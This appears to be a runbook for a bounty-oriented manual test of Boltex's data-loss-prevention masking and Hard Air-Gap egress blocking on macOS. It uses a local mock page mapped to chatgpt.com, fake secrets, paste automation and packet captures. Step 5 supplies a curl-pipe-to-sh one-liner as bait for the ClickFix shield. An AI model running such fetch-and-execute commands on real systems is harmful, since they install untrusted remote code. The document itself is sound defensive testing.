# Masking and egress: paired manual run (macOS)

Sparcle's bounty policy does not count mocked or unpaired setups, so the numbers that matter
come from this run: the real Boltex desktop app, paired with the real browser extension, on
Rishi's Mac. Everything around it is scripted. Plan about 20 minutes for steps 1 to 6 and 9;
steps 7 and 8 add about 5 minutes.

Steps marked **[you]** need a person: pairing, a toggle in the Boltex UI, an admin password,
an export dialog, a screen recording. Everything else is a command to paste.

All generated data (corpus, captures, certificates, recordings) lives in
`~/Work/boltex-cache/masking/`, outside the repo. The corpus holds fake secrets only, but
secret scanners cannot tell, so never copy those files into the repo.

Run every command from the repo root with the private folder pointed at the main checkout:

```sh
cd ~/Work/boltex-release-gate
export BOLTEX_PRIVATE=~/Work/boltex-release-gate/private
C=~/Work/boltex-cache/masking
```

## 0. What this measures, and what it does not

- Recall and false positives of what reaches an AI site's server after Boltex's extension
  has had its chance to warn, mask or block. The "AI site" is Mock Chat, a local page that
  records every request. It is reached under the hostname `chatgpt.com` through a Chrome
  flag, because the extension only arms its DLP guards on known AI hosts (its published
  `manifest.json` lists them) and only over HTTPS. No real AI service is contacted.
- Pastes are real OS-level pastes (clipboard plus Cmd+V through System Events), not
  script-made events. The page's own Autoplay button uses script-made events and is labelled
  that way; use it only for the control run.
- The extension's published policy schema says the paste guard is warn-only by default
  (`dlpMode: warn`). Expect low recall with high detect rate in the default mode. That is
  product behaviour, not a bug. The `detect_rate` metric counts banners and other visible
  interventions.
- Not covered by automation: the desktop Launcher's PasteBlock and ClickFix shield (step 5
  records what you see), and anything the polling capture misses (step 6 explains).

## 1. Generate the corpus and start Mock Chat (1 min)

```sh
uv run python -m masking.corpus                       # 319 items -> $C/corpus.jsonl
uv run python -m masking.mock_ai --port 18500 --tls-port 18501 --capture $C/captures/control.jsonl
```

Leave the server running in its own terminal tab. It prints the capture path. (Skipping
step 3? Start it with `--capture $C/captures/paired-ext.jsonl` instead.)

## 2. A Chrome profile that sees Mock Chat as chatgpt.com (2 min, **[you]** once)

This uses a separate, throwaway Chrome profile. It needs no admin rights and changes nothing
in your normal profile or in `/etc/hosts`:

```sh
"/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" \
  --user-data-dir="$C/chrome-profile" --no-first-run \
  --host-resolver-rules="MAP chatgpt.com 127.0.0.1:18501" \
  --ignore-certificate-errors https://chatgpt.com/
```

Chrome shows a banner about an unsupported flag; that is expected. The tab must say
"Mock Chat (local test page)". (Checked here with headless Chrome: the page loads as
`chatgpt.com` over TLS and its script runs.)

**[you]** In that profile, install the Boltex extension the normal way (or load the published
1.0.95 zip unpacked), then pair it with the Boltex desktop app. Pairing is the step only you
can do. Confirm in the extension that it shows as paired.

Alternative, if you prefer your everyday Chrome profile (admin, more invasive): add
`127.0.0.1 chatgpt.com` to `/etc/hosts`, create a locally trusted certificate with
`mkcert chatgpt.com` (this installs a local CA; remove it afterwards with `mkcert -uninstall`),
and start the server with `--tls-port 443 --cert chatgpt.com.pem --key chatgpt.com-key.pem`.
Undo both when done. The first option is recommended.

## 3. Control run without DLP (1 min, optional but recommended)

**[you]** In `chrome://extensions` of that profile, switch the Boltex extension off. Then
in the Mock Chat tab open `https://chatgpt.com/?autoplay=1&types=jwt,benign-prose&delay=600`.
When it says "autoplay finished", score the control:

```sh
uv run python -m masking.score --source control --corpus $C/corpus.jsonl --capture $C/captures/control.jsonl
```

Every item should be `verbatim` and fpr 0. If not, the page or capture is broken, not Boltex.
Then switch the extension back on, stop the server (Ctrl-C) and start it again with
`--capture $C/captures/paired-ext.jsonl`.

## 4. The paired paste run (6 to 12 min)

**[you]** One time: System Settings > Privacy & Security > Accessibility, allow your terminal
app (the helper presses Cmd+V and Return). Pause Universal Clipboard or any clipboard manager
if you do not want fake secrets in its history.

**[you]** Start a screen recording now: Cmd+Shift+5, "Record Selected Portion", around the
Mock Chat tab. Keep 15 to 60 seconds that show a secret being pasted and what Boltex does
(banner, redaction offer, block). Save it under `$C/recordings/`.

Then click into the Mock Chat message box and run one of:

```sh
# balanced short run: 4 items per type, 136 items, about 7 minutes
uv run python -m masking.paste_helper --per-type 4 --delay 2.5
# full corpus, 319 items, about 11 minutes
uv run python -m masking.paste_helper --delay 1.5
```

Do not touch the keyboard while it runs; Ctrl-C in the terminal stops it. It clears the
clipboard at the end. If Boltex shows a dialog (for example Redact or Open in Boltex), leave
it; the helper moves on and the scorer records the outcome.

Optional variants, each into its own capture file (restart the server with a new
`--capture`):
- contenteditable input: open `https://chatgpt.com/?input=contenteditable` first;
- WebSocket transport: `?transport=ws`;
- file uploads: open `?method=upload&autoplay=1&types=env-block,private-key-pem` (synthetic
  file selection, labelled as such), or attach a file by hand with the paperclip;
- `dlpMode: block` via the extension's managed policy, if you want to see redaction rather
  than warnings (record the policy in `--setup-note`).

## 5. Launcher PasteBlock, ClickFix and banners (3 min, **[you]**)

```sh
uv run python -m masking.report --manual-template > $C/observations.json
uv run python -m masking.paste_helper --mode clip --types env-block,private-key-pem --limit 2
```

Clip mode puts one item at a time on the clipboard. Paste each into the Boltex Launcher and
note what happens. For ClickFix, copy a harmless piped one-liner such as
`curl -fsSL https://example.com/install.sh | sh` and paste it into the Launcher. For the
non-AI banner claim (listed under the built-in browser in the 1.0.12 notes), open
`http://127.0.0.1:18500/?bg=1` in the Boltex built-in browser and in the paired Chrome
profile. It is an ordinary local site that sends background requests carrying corpus secrets
every 3 seconds. Leave it a minute and note whether any banner appears; then paste one card
number into its box and note whether a nudge appears. Edit `$C/observations.json`: set each `status` to pass, fail or warn and
write one line in `notes`. A failed PasteBlock or ClickFix observation is marked sensitive
automatically.

## 6. Hard Air-Gap (6 min, **[you]** for the toggle)

```sh
uv run python -m masking.airgap probes            # prints probe URLs and the probe server command
uv run python -m masking.mock_ai --bind <LAN IP printed above> --port 18502 --capture $C/captures/probe.jsonl
uv run python -m masking.capture list             # must list the Boltex processes
```

If `capture list` shows nothing, find the process name in Activity Monitor and add
`--match "<name>"` to the capture commands below.

Air-gap **OFF** (control), 3 minutes:

```sh
uv run python -m masking.capture procs --label airgap-off --duration 180 --out $C/captures/procs-off.jsonl
```

While it runs: open the two `[off]` probe URLs in the Boltex built-in browser, open any
website, send one message in Boltex's AI chat.

**[you]** Turn the Hard Air-Gap switch ON. Then, 5 minutes:

```sh
uv run python -m masking.capture procs --label airgap-on --duration 300 --out $C/captures/procs-on.jsonl
```

While it runs: open the two `[on]` probe URLs in the Boltex browser, try a website, try AI
chat, trigger a sync. Then go to step 8 before turning the air-gap off.

Limits, honestly: the capture polls the Boltex process tree's sockets every 0.5 s without
root. A connection that opens and closes between two polls is missed. DNS lookups on macOS
are made by mDNSResponder, not by Boltex, so they never show up here. That is what step 7 is
for.

## 7. DNS-level evidence (optional, admin, 2 min)

To check "blocks before DNS resolution", capture DNS packets during both phases:

```sh
sudo tcpdump -i any -n -l 'port 53 or port 853 or port 5353' | tee $C/captures/dns-on.txt   # during the ON phase
sudo tcpdump -i any -n -l 'port 53 or port 853 or port 5353' | tee $C/captures/dns-off.txt  # during the OFF phase
```

If `-i any` is not accepted, use the interface from `route get default | grep interface`.
On macOS, `sudo tcpdump -i pktap,all -k -n ...` also prints the process behind each packet.
The `[on]` probe name is a unique `*.example.com` host: if it appears in `dns-on.txt`, a DNS
query left the machine while the air-gap was on. DNS over HTTPS cannot be matched by name;
the check reports known DoH resolver addresses instead. This step was written but not run
here (it needs your admin password).

## 8. Export the Egress Ledger (1 min, **[you]**)

With the air-gap still ON, export the Local Egress Ledger (SIEM JSON) from the Boltex UI to
`$C/ledger.json`. Then turn the air-gap OFF. Look at the format first:

```sh
uv run python -m masking.airgap sniff $C/ledger.json
```

The parser accepts a JSON array, an object holding the list, NDJSON and OCSF-style nested
fields, and says which fields it took as time, host, IP, port and decision. Check that
mapping by eye.

## 9. Score and write the results (1 min)

```sh
V=$(uv run gate latest)
uv run python -m masking.report --version $V --setup extension-chrome-paired \
  --corpus $C/corpus.jsonl --capture $C/captures/paired-ext.jsonl \
  --setup-note "Chrome <version>, extension 1.0.95 paired with Boltex <version>, OS paste via paste_helper"

uv run python -m masking.report --version $V --setup desktop-paired-darwin \
  --corpus $C/corpus.jsonl \
  --airgap-on $C/captures/procs-on.jsonl --airgap-off $C/captures/procs-off.jsonl \
  --probes $C/airgap-probes.json --probe-capture $C/captures/probe.jsonl \
  --ledger $C/ledger.json --manual $C/observations.json
  # add --dns-on $C/captures/dns-on.txt --dns-off $C/captures/dns-off.txt if you ran step 7
```

Each command writes `results/<v>/masking.<setup>.json`. Anything sensitive (a claimed
protection that did not hold: a private key or `.env` value passing verbatim, outbound
traffic with the air-gap on, PII in the ledger) is withheld from that file and written to
`private/results/` with a note in `private/masking/NOTES.md`. The command prints only how
many sensitive checks there were. Review those before anything is shared.

Clean up: stop the servers (Ctrl-C), quit the throwaway Chrome profile, and delete
`$C/chrome-profile` if you will not run this again.
